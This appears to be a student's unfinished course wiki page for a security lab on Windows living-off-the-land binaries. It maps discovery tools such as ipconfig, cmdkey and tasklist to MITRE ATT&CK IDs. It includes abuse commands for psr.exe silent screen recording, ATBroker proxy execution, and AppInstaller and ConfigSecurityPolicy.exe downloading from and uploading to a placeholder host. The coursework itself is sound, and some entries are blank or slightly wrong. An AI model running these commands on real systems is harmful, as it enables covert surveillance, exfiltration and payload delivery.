## [Module 3](https://github.com/sophialevasseur/SEC-335/wiki/Module-3)

# 🌲Task 1: LOLBin Identification and Documentation🌲 
### ⭐Objective⭐
Read both advisories and extract every LOLBin referenced. Update your Tech Journal mapping each binary to its legitimate purpose, abuse capability, and MITRE ATT&CK technique ID.

<img width="726" height="100" alt="image" src="https://github.com/user-attachments/assets/890c2161-24c7-47c5-ad62-2eec2db5495e" />

***
### ⭐Steps⭐
1. Open both advisories (ACSC and NSA/CISA PDF).
2. Scan for every Windows binary mentioned as abused by threat actors.
3. For each binary, record:
   * Binary name and full path (e.g., C:\Windows\System32\certutil.exe)
   * Its legitimate, intended function
   * How threat actors abuse it
   * The applicable MITRE ATT&CK technique and sub-technique ID (Search for the binary on the Mitre ATT&CK site)
4. Document at least 12 distinct LOLBins. Prioritize binaries that appear in both advisories.

## [🚀Task 1🚀](https://github.com/sophialevasseur/SEC-335/wiki/Week-3-%E2%80%90-Living-off-the-Land-(Task-1))

### ❓Questions to Answer❓
1. Which LOLBin appears in both advisories? 
   * 
2. Why do state-sponsored actors prefer LOLBins over custom malware? 
   * 
3. What is the "living off the land" naming convention based on?
   * 
 

# 🌲Task 2: Discovery and Reconnaissance LOLBin Execution🌲
### ⭐Objective⭐
Execute LOLBins used for system discovery and reconnaissance. Capture output and explain what each reveals to an attacker.

From the threat reports, select 8 LOLBins that are used for discovery and reconnaissance. The advisories reference binaries such as system information gatherers, network configuration tools, user enumeration utilities, process listing tools, domain trust explorers, and credential discovery commands.

### ⭐Steps/prep⭐
For each LOLBin you select:
   1. Figure out the correct command and flags to run
   2. Execute it on your Windows 10 VM
   3. Capture the output (screenshot)
   4. Explain what the output reveals to an attacker
   5. Map it to a MITRE ATT&CK technique

## 🌹Reconnaissance & System Discovery LOLBins🌹 
### 1: 🌻`ipconfig`🌻
* The exact command you ran:
   *  `ipconfig /all`
* a screenshot of YOUR output:
<img width="542" height="431" alt="image" src="https://github.com/user-attachments/assets/ee65cd47-0560-4090-9e52-51db177608ec" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * An attacker can use `inconfig` in the discovery portion of their attack, learning crucial information about a users system such as ipv4/6, subnet mask, default gateway, DNS servers, etc. 
* The MITRE ATT&CK technique ID:
   * ipconfig: **S0100**
   * System Network Configuration Discovery: **T1016**

***


### 2: 🌻`Cmdkey`🌻
* The exact command you ran:
   *  `cmdkey /list`
* a screenshot of YOUR output:

<img width="369" height="230" alt="image" src="https://github.com/user-attachments/assets/948d2d1b-d53d-4434-aa6c-98377615a9e7" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * By running the `cmdkey` lolbin, attackers expose the contents of the _Windows Credential Manager_ for the current user session.
* The MITRE ATT&CK technique ID:
   * Credentials from Password Stores: **T1555**
   * Windows Credential Manager: **T1555.004**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Cmdkey/)

***

### 3: 🌻`arp`🌻
* The exact command you ran:
   *  `arp -a`
* a screenshot of YOUR output:

<img width="372" height="511" alt="image" src="https://github.com/user-attachments/assets/6abe1dca-e630-499f-942f-8ba85bcd8871" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * This command shows attackers all the hosts on the same subnet as their victim. It can be used to find neighboring machines without sending any network traffic out.
* The MITRE ATT&CK technique ID:
   * ARP cache poisoning: **T1557.002**
   * Adversary-in-the-Middle: **T1557**
   * arp: **S0099**

***

### 4: 🌻`Psr`🌻
* The exact command you ran:
   *  `psr.exe /start /output C:\Windows\Temp\file.zip /sc 1 /gui 0`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers use silent command-line switches to record user screen actions, mouse clicks, and keyboard inputs into an encrypted ZIP file containing an MHTML report.
* The MITRE ATT&CK technique ID:
   * Screen Capture: **T1113**
   * Archive via Utility: **T1560.001**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Psr/)

### 5: 🌻`systeminfo`🌻
1. The exact command you ran:
   *  `systeminfo`
2. a screenshot of YOUR output:

<img width="466" height="240" alt="image" src="https://github.com/user-attachments/assets/f39ae764-cf7e-4ddd-bdfe-2034bb2b4626" />

***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * The `systeminfo` command gives an attacker access to the Windows OS config, hardware architecture, and patch level. This kind of information is ideal for an attacker to find in the discovery phase because they have obtained all necessary info to plan privilege escalation and lateral movement. 
4. The MITRE ATT&CK technique ID:
    * System Information Discovery: **T1082**
    * Software ID: **S0096** 

***

### 6: 🌻`tasklist`🌻
1. The exact command you ran:
   *  `tasklist /v`
2. a screenshot of YOUR output:

<img width="774" height="232" alt="image" src="https://github.com/user-attachments/assets/00ae6292-d2f9-4cfe-a1d7-9f21c59d4407" />

***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * Running the `tasklist` command will give an attacker a map of all the running processes and system architecture on their target machine.
4. The MITRE ATT&CK technique ID:
    * Process Discovery: **T1057**
    * Software ID: **S0057**

***

### 7: 🌻`nltest`🌻
1. The exact command you ran:
   *  
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * The command `nltest` is useful to attackers after they gain access to a systems AD. Once they are in they can use it for reconnaissance, domain enumeration, and identifying trust relationships. 
4. The MITRE ATT&CK technique ID:
    * Domain trust discovery: **T1482**
    * Software ID: **S0359**


### 8: 🌻`gpresult`🌻
1. The exact command you ran:
   *  `gpresult /r`
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * The `gpresult` command essentially gives attackers a list of the organizations AD security policies and the network architecture of the compromised machine. 
4. The MITRE ATT&CK technique ID:
    * Group Policy enumeration: **T1615**

### ❓Questions to Answer❓
1. Which binary revealed the most useful information for lateral movement? 
   * ...
2. Which binary's output would be most suspicious to a defender? 
   * ...
3. Why might a threat actor use wmic.exe instead of PowerShell for system queries?
   * ...

# 🌲Task 3: Execution, Download, and Defense Evasion LOLBin Execution🌲
### ⭐Objective⭐
Execute LOLBins used for file download, code execution, and defense evasion. Capture output and explain how each technique evades detection.

From the threat reports, select 6 LOLBins that are used for execution, download, or defense evasion. The advisories reference binaries used to download remote files, execute scripts without writing to disk, run code through legitimate system utilities, and bypass application allowlisting.

### ⭐Steps⭐
* For each LOLBin you select:
   1. Figure out the correct command and flags to run
   2. Execute a benign demonstration on your Windows 10 VM (create a C:\temp folder first, clean up after each test)
   3. Capture the output (screenshot)
   4. Explain why this technique evades detection
   5. Map it to a MITRE ATT&CK technique

## 🌹Execution, Download, or Defense Evasion LOLBins🌹
### 1: 🌻`Atbroker.exe`🌻
* The exact command you ran:
   *  `ATBroker.exe /start malware`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * EXPLAIN
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)

### 2: 🌻`change.exe`🌻
* The exact command you ran:
   *  `change.exe champuser`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * If an attacker uses change.exe they can gain the ability to perform System Binary Proxy Execution.
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [source](https://lolbas-project.github.io/lolbas/Binaries/Change/)

### 3: 🌻`AppInstaller.exe`🌻
* The exact command you ran:
   *  `start ms-appinstaller://?source=https://www.example.org/file.exe`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Allows attackers to bypass built-in browser warnings and security filters like Microsoft Defender SmartScreen when tricking users into installing malicious software.
* The MITRE ATT&CK technique ID:
    * Ingress Tool Transfer: **T1105**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/AppInstaller/)

### 4: 🌻`ConfigSecurityPolicy.exe`🌻
* The exact command you ran:
 * Upload:
   *  `ConfigSecurityPolicy.exe C:\Windows\Temp\file.ext https://www.example.org/file.ext`
 * Download
   *  `ConfigSecurityPolicy.exe https://www.example.org/file.ext`

* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers can use `ConfigSecurityPolicy` to download malicious payloads or upload data without triggering security alarms.
* The MITRE ATT&CK technique ID:
    * Exfiltration Over Web Service: **T1567**
* 

### 5: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### 6: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### ❓Questions to Answer❓
1. Which LOLBin can download files without triggering typical firewall alerts?
   * ...
2. How can regsvr32.exe execute code without writing files to disk?
   * ...
3. Why is msbuild.exe dangerous in environments with .NET installed?
   * ...
